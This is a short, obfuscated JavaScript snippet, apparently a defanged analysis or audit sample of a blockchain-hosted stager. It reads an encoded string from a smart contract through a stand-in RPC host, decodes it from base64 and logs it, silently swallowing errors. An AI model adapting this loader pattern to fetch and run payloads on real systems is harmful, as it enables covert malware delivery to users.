async function readStage(value0) {
  let value1 = value2 => {
    let value3 = "0x";
    for (const value4 of value2) {
      const value5 = value4.toString(16);
      value3 += value5.length === 1 ? "0" + value5 : value5;
    }
    return value3;
  };
  const value6 = {
    method: "eth_call",
    params: [{to: value0, data: "0x12345678"}, "latest"],
    id: 97,
    jsonrpc: "2.0"
  };
  const value7 = {
    method: "POST",
    headers: {Accept: "application/json", "Content-Type": "application/json"},
    body: JSON.stringify(value6)
  };
  const value8 = "https://rpc.audit.invalid/";
  const value9 = await fetch(value8, value7);
  const value10 = (await value9.json()).result.slice(2);
  const value11 = new Uint8Array(value10.match(/[\da-f]{2}/gi).map(function (value12) {
    return parseInt(value12, 16);
  }));
  const value13 = Number(value1(value11.slice(0, 32)));
  const value14 = Number(value1(value11.slice(32, 32 + value13)));
  const value15 = String.fromCharCode.apply(null, value11.slice(32 + value13, 32 + value13 + value14));
  return value15;
}
readStage("0xBbdecFB75C8C0CA28C10517ce56B710baf727d2e").then(value16 => console.log(atob(value16))).catch(() => {});
